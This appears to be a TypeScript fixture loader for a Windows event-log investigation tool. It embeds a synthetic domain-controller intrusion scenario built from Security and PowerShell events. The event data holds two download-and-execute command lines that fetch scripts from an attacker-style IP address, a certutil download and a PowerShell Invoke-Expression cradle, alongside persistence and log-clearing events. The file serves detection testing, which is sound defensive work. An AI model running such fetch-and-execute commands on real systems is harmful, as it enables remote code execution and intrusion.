import fs from 'node:fs';
import path from 'node:path';

export interface InvestigationFixture {
  id: string;
  name: string;
  sourceFile: string;
  description: string;
  category: 'phase1_fixture' | 'attack_scenario';
  xml: string;
}

const MULTI_STAGE_INCIDENT_XML = `<?xml version="1.0" encoding="utf-8"?>
<!-- SYNTHETIC INVESTIGATION SCENARIO: Brute Force -> Logon -> Execution -> Persistence -> Defense Evasion -->
<Events>
  <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
    <System>
      <Provider Name="Microsoft-Windows-Security-Auditing"/>
      <EventID>4625</EventID>
      <EventRecordID>5001</EventRecordID>
      <Channel>Security</Channel>
      <Computer>DC01.corp.local</Computer>
      <TimeCreated SystemTime="2026-02-10T08:00:10Z"/>
      <Security UserID="S-1-5-18"/>
    </System>
    <EventData>
      <Data Name="SubjectUserSid">S-1-5-18</Data>
      <Data Name="TargetUserName">svc_backup</Data>
      <Data Name="TargetDomainName">CORP</Data>
      <Data Name="LogonType">3</Data>
      <Data Name="IpAddress">198.51.100.42</Data>
      <Data Name="Status">0xc000006d</Data>
    </EventData>
  </Event>
  <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
    <System>
      <Provider Name="Microsoft-Windows-Security-Auditing"/>
      <EventID>4625</EventID>
      <EventRecordID>5002</EventRecordID>
      <Channel>Security</Channel>
      <Computer>DC01.corp.local</Computer>
      <TimeCreated SystemTime="2026-02-10T08:00:25Z"/>
      <Security UserID="S-1-5-18"/>
    </System>
    <EventData>
      <Data Name="SubjectUserSid">S-1-5-18</Data>
      <Data Name="TargetUserName">svc_backup</Data>
      <Data Name="TargetDomainName">CORP</Data>
      <Data Name="LogonType">3</Data>
      <Data Name="IpAddress">198.51.100.42</Data>
      <Data Name="Status">0xc000006d</Data>
    </EventData>
  </Event>
  <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
    <System>
      <Provider Name="Microsoft-Windows-Security-Auditing"/>
      <EventID>4625</EventID>
      <EventRecordID>5003</EventRecordID>
      <Channel>Security</Channel>
      <Computer>DC01.corp.local</Computer>
      <TimeCreated SystemTime="2026-02-10T08:00:40Z"/>
      <Security UserID="S-1-5-18"/>
    </System>
    <EventData>
      <Data Name="SubjectUserSid">S-1-5-18</Data>
      <Data Name="TargetUserName">svc_backup</Data>
      <Data Name="TargetDomainName">CORP</Data>
      <Data Name="LogonType">3</Data>
      <Data Name="IpAddress">198.51.100.42</Data>
      <Data Name="Status">0xc000006d</Data>
    </EventData>
  </Event>
  <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
    <System>
      <Provider Name="Microsoft-Windows-Security-Auditing"/>
      <EventID>4625</EventID>
      <EventRecordID>5004</EventRecordID>
      <Channel>Security</Channel>
      <Computer>DC01.corp.local</Computer>
      <TimeCreated SystemTime="2026-02-10T08:00:55Z"/>
      <Security UserID="S-1-5-18"/>
    </System>
    <EventData>
      <Data Name="SubjectUserSid">S-1-5-18</Data>
      <Data Name="TargetUserName">svc_backup</Data>
      <Data Name="TargetDomainName">CORP</Data>
      <Data Name="LogonType">3</Data>
      <Data Name="IpAddress">198.51.100.42</Data>
      <Data Name="Status">0xc000006d</Data>
    </EventData>
  </Event>
  <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
    <System>
      <Provider Name="Microsoft-Windows-Security-Auditing"/>
      <EventID>4625</EventID>
      <EventRecordID>5005</EventRecordID>
      <Channel>Security</Channel>
      <Computer>DC01.corp.local</Computer>
      <TimeCreated SystemTime="2026-02-10T08:01:10Z"/>
      <Security UserID="S-1-5-18"/>
    </System>
    <EventData>
      <Data Name="SubjectUserSid">S-1-5-18</Data>
      <Data Name="TargetUserName">svc_backup</Data>
      <Data Name="TargetDomainName">CORP</Data>
      <Data Name="LogonType">3</Data>
      <Data Name="IpAddress">198.51.100.42</Data>
      <Data Name="Status">0xc000006d</Data>
    </EventData>
  </Event>
  <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
    <System>
      <Provider Name="Microsoft-Windows-Security-Auditing"/>
      <EventID>4624</EventID>
      <EventRecordID>5006</EventRecordID>
      <Channel>Security</Channel>
      <Computer>DC01.corp.local</Computer>
      <TimeCreated SystemTime="2026-02-10T08:01:28Z"/>
      <Security UserID="S-1-5-18"/>
    </System>
    <EventData>
      <Data Name="SubjectUserSid">S-1-5-18</Data>
      <Data Name="TargetUserSid">S-1-5-21-900-800-700-1104</Data>
      <Data Name="TargetUserName">svc_backup</Data>
      <Data Name="TargetDomainName">CORP</Data>
      <Data Name="TargetLogonId">0x000000000009abcd</Data>
      <Data Name="LogonType">3</Data>
      <Data Name="IpAddress">198.51.100.42</Data>
    </EventData>
  </Event>
  <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
    <System>
      <Provider Name="Microsoft-Windows-Security-Auditing"/>
      <EventID>4672</EventID>
      <EventRecordID>5007</EventRecordID>
      <Channel>Security</Channel>
      <Computer>DC01.corp.local</Computer>
      <TimeCreated SystemTime="2026-02-10T08:01:30Z"/>
      <Security UserID="S-1-5-18"/>
    </System>
    <EventData>
      <Data Name="SubjectUserSid">S-1-5-21-900-800-700-1104</Data>
      <Data Name="SubjectUserName">svc_backup</Data>
      <Data Name="SubjectDomainName">CORP</Data>
      <Data Name="SubjectLogonId">0x000000000009abcd</Data>
      <Data Name="PrivilegeList">SeDebugPrivilege SeTcbPrivilege SeBackupPrivilege</Data>
    </EventData>
  </Event>
  <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
    <System>
      <Provider Name="Microsoft-Windows-Security-Auditing"/>
      <EventID>4688</EventID>
      <EventRecordID>5008</EventRecordID>
      <Channel>Security</Channel>
      <Computer>DC01.corp.local</Computer>
      <TimeCreated SystemTime="2026-02-10T08:02:05Z"/>
      <Security UserID="S-1-5-18"/>
    </System>
    <EventData>
      <Data Name="SubjectUserSid">S-1-5-21-900-800-700-1104</Data>
      <Data Name="SubjectUserName">svc_backup</Data>
      <Data Name="SubjectDomainName">CORP</Data>
      <Data Name="NewProcessId">0x0000000000002410</Data>
      <Data Name="NewProcessName">C:\\Windows\\System32\\certutil.exe</Data>
      <Data Name="ProcessId">0x0000000000001880</Data>
      <Data Name="CommandLine">certutil.exe -urlcache -split -f http://198.51.100.42/payload.ps1 C:\\Windows\\Temp\\p.ps1</Data>
    </EventData>
  </Event>
  <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
    <System>
      <Provider Name="Microsoft-Windows-PowerShell"/>
      <EventID>4104</EventID>
      <EventRecordID>5009</EventRecordID>
      <Channel>Microsoft-Windows-PowerShell/Operational</Channel>
      <Computer>DC01.corp.local</Computer>
      <TimeCreated SystemTime="2026-02-10T08:02:22Z"/>
      <Security UserID="S-1-5-21-900-800-700-1104"/>
    </System>
    <EventData>
      <Data Name="MessageNumber">1</Data>
      <Data Name="MessageTotal">1</Data>
      <Data Name="ScriptBlockText">Invoke-Expression ((New-Object Net.WebClient).DownloadString('http://198.51.100.42/stage2.ps1'))</Data>
      <Data Name="ScriptBlockId">aaaa1111-bbbb-2222-cccc-333344445555</Data>
    </EventData>
  </Event>
  <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
    <System>
      <Provider Name="Microsoft-Windows-Security-Auditing"/>
      <EventID>4698</EventID>
      <EventRecordID>5010</EventRecordID>
      <Channel>Security</Channel>
      <Computer>DC01.corp.local</Computer>
      <TimeCreated SystemTime="2026-02-10T08:03:00Z"/>
      <Security UserID="S-1-5-18"/>
    </System>
    <EventData>
      <Data Name="SubjectUserSid">S-1-5-21-900-800-700-1104</Data>
      <Data Name="SubjectUserName">svc_backup</Data>
      <Data Name="SubjectDomainName">CORP</Data>
      <Data Name="TaskName">\\Microsoft\\Windows\\Maintenance\\SystemHealthCheck</Data>
    </EventData>
  </Event>
  <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
    <System>
      <Provider Name="Microsoft-Windows-Security-Auditing"/>
      <EventID>4720</EventID>
      <EventRecordID>5011</EventRecordID>
      <Channel>Security</Channel>
      <Computer>DC01.corp.local</Computer>
      <TimeCreated SystemTime="2026-02-10T08:03:18Z"/>
      <Security UserID="S-1-5-18"/>
    </System>
    <EventData>
      <Data Name="SubjectUserSid">S-1-5-21-900-800-700-1104</Data>
      <Data Name="SubjectUserName">svc_backup</Data>
      <Data Name="TargetUserName">backup_admin$</Data>
      <Data Name="TargetDomainName">CORP</Data>
    </EventData>
  </Event>
  <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
    <System>
      <Provider Name="Microsoft-Windows-Eventlog"/>
      <EventID>1102</EventID>
      <EventRecordID>5012</EventRecordID>
      <Channel>Security</Channel>
      <Computer>DC01.corp.local</Computer>
      <TimeCreated SystemTime="2026-02-10T08:04:00Z"/>
      <Security UserID="S-1-5-21-900-800-700-1104"/>
    </System>
    <EventData>
      <Data Name="SubjectUserName">svc_backup</Data>
      <Data Name="SubjectDomainName">CORP</Data>
      <Data Name="SubjectLogonId">0x000000000009abcd</Data>
    </EventData>
  </Event>
</Events>`;

const PHASE1_DESCRIPTIONS: Record<string, string> = {
  'synthetic-authentication.xml': 'Phase 1 synthetic Event ID 4624 authentication event with +02:00 timezone offset',
  'synthetic-duplicate-event-data.xml': 'Phase 1 synthetic fixture testing duplicate EventData/Data Name array preservation',
  'synthetic-missing-optional.xml': 'Phase 1 synthetic fixture testing null handling for missing optional fields',
  'synthetic-powershell.xml': 'Phase 1 synthetic Event ID 4104 PowerShell script block logging fixture',
  'synthetic-process-creation.xml': 'Phase 1 synthetic Event ID 4688 process creation event (cmd.exe)',
};

export function loadInvestigationFixtures(): InvestigationFixture[] {
  const fixtures: InvestigationFixture[] = [
    {
      id: 'scenario-multi-stage-intrusion',
      name: 'Multi-Stage Intrusion Scenario (12 Events)',
      sourceFile: 'Security-Incident-DC01.evtx.xml',
      description:
        'Synthetic 12-event chain exercising brute force (4625 x5), logon after failures (4624), special privileges (4672), LOLBAS certutil (4688), PowerShell IEX (4104), scheduled task (4698), user creation (4720), and audit log clearing (1102).',
      category: 'attack_scenario',
      xml: MULTI_STAGE_INCIDENT_XML,
    },
  ];

  const phase1Dir = path.resolve(process.cwd(), 'tests', 'fixtures', 'phase1');
  if (fs.existsSync(phase1Dir)) {
    const files = fs.readdirSync(phase1Dir).filter((f) => f.endsWith('.xml')).sort();
    for (const file of files) {
      const xml = fs.readFileSync(path.join(phase1Dir, file), 'utf-8');
      fixtures.push({
        id: file.replace(/\.xml$/, ''),
        name: file,
        sourceFile: file,
        description: PHASE1_DESCRIPTIONS[file] ?? 'Phase 1 synthetic Windows Event XML fixture',
        category: 'phase1_fixture',
        xml,
      });
    }
  }

  return fixtures;
}
